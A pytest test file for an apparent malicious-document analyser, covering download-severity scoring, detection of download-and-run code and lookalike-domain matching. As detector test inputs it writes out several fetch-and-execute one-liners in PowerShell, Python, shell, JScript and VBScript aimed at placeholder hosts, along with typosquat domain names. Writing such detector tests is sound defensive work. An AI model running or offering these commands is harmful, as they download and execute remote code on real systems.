"""What the check on ordinary files found (scripts/benign_check.py). Every file is invented."""

from __future__ import annotations

import importlib
import io
import sys
import zipfile
from pathlib import Path

import pytest

from docutracex import analyze, cases, domainsim
from docutracex.resolve.sinks import _download_severity
from docutracex.storage import CasePaths, read_json


def test_an_office_file_with_a_broken_index_does_not_stop_the_case(tmp_path) -> None:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document xmlns:w='x'/>")
    raw = buf.getvalue().replace(b"PK\x01\x02", b"PK\x01\x00")              # the end record is right, the index is not
    m = cases.create_case(io.BytesIO(raw), "factura.docx", cases_dir=tmp_path)
    analyze.analyze_case(tmp_path / m["analysis_id"])
    found = read_json(CasePaths(m["analysis_id"], cases_dir=tmp_path).subresult("findings"))["findings"]
    assert "not_a_zip" in {f["rule"] for f in found}


@pytest.mark.parametrize(("d", "want"), [
    ({"url": "https://visor.example/a.json", "use": "returns it to the script"}, "medium"),
    ({"url": "https://visor.example/a.msi", "use": "saves it to C:\\Temp\\a.msi"}, "medium"),
    ({"url": "https://visor.example/a.msi", "use": "saves it to C:\\Temp\\a.msi and runs it"}, "high"),
    ({"url": "https://visor.example/a", "use": "runs it as code (Invoke-Expression)"}, "high"),
    ({"url": "https://visor.example/a", "use": "returns it to the script", "then": ["base64"]}, "high"),
    ({"url": "https://visor.example/a", "use": "returns it to the script", "recipe": ["base64"]}, "high"),
    ({"url": "http://198.51.100.7/a", "use": "saves it"}, "high"),
    ({"url": "<computed>", "use": "saves it", "resolved": False}, "high")])
def test_a_download_is_as_serious_as_what_is_done_with_it(d: dict, want: str) -> None:
    assert _download_severity({"resolved": True, "recipe": [], **d}) == want


@pytest.mark.parametrize(("lang", "code"), [
    ("ps_eval", "iwr https://visor.example/x.exe -OutFile C:\\Temp\\x.exe; & C:\\Temp\\x.exe"),
    ("ps_eval", "iwr https://visor.example/i.ps1 -OutFile i.ps1; .\\i.ps1"),
    ("ps_eval", "iwr https://visor.example/x.exe -OutFile $env:TEMP\\x.exe; Start-Process $env:TEMP\\x.exe"),
    ("py_eval", "import urllib.request,subprocess\nurllib.request.urlretrieve('https://visor.example/x.exe','x.exe')\nsubprocess.Popen(['x.exe'])"),
    ("sh_eval", "wget https://visor.example/i.sh -O /tmp/i.sh && bash /tmp/i.sh"),
    ("js_eval", "var a=new ActiveXObject('Windows'+'Installer.Installer'); a.UILevel=2; a['InstallProduct']('https://visor.example/'+'a.php');"),
    ("vbs_eval", "Set a=CreateObject(\"WindowsInstaller.Installer\")\na.InstallProduct \"http://visor.example/a.msi\""),
    ("ps_eval", "$a=New-Object -ComObject WindowsInstaller.Installer; $a.InstallProduct('https://visor.example/a.msi')")])
def test_a_download_that_is_run_is_high(lang: str, code: str) -> None:
    got = importlib.import_module(f"docutracex.resolve.{lang}").resolve(code).findings("x")
    assert [f["severity"] for f in got if f["rule"].endswith("_resolved_download")] == ["high"], got


def test_the_installer_sample() -> None:
    sys.path.insert(0, str(Path(__file__).parent))
    from test_js_techniques import _ms

    from docutracex.resolve import js_eval
    d = js_eval.resolve(_ms().msi_installer_js().decode()).downloads
    assert [(x["url"], x["use"]) for x in d] == [("https://factura-sync.example.net/visor.php?id=2026-0187", "installs it (MSI)")]


def test_a_download_that_is_only_deleted_is_not() -> None:
    from docutracex.resolve import ps_eval
    got = ps_eval.resolve("iwr https://visor.example/a.zip -OutFile C:\\Temp\\a.zip; cmd /c del C:\\Temp\\a.zip").findings("x")
    assert [f["severity"] for f in got if f["rule"].endswith("_resolved_download")] == ["medium"]


@pytest.mark.parametrize(("host", "brand", "like"), [
    ("chromedriver.example.org", "onedrive", False), ("finance.organismo.example", "binance", False), ("email.example", "gmail", False), ("finance.example", "binance", False),
    ("myoutlok365.example", "outlook", True), ("secure-onedrlve.example", "onedrive", True), ("onedrlvefiles.example", "onedrive", True), ("blnance.example", "binance", True),
    ("bnance.example", "binance", True), ("emaill.example", "gmail", False)])
def test_ordinary_words_are_not_copies_of_a_brand(host: str, brand: str, like: bool) -> None:
    th = {"short_len": 5, "short_dist": 1, "long_len": 9, "long_dist": 2, "xlong_dist": 3, "min_len": 4}
    assert bool(domainsim.compare(host, brand, "brand", th)) is like


def test_two_letters_of_a_short_brand_are_not_a_copy() -> None:
    th = {"short_len": 5, "short_dist": 1, "long_len": 9, "long_dist": 2, "xlong_dist": 3, "min_len": 4}
    assert domainsim.compare("jmason.example", "amazon", "brand", th)["score"] < domainsim._FAR
    assert domainsim.compare("amazom.example", "amazon", "brand", th)["score"] >= domainsim._FAR
    assert domainsim.compare("micosoftt.example", "microsoft", "brand", th)["score"] >= domainsim._FAR
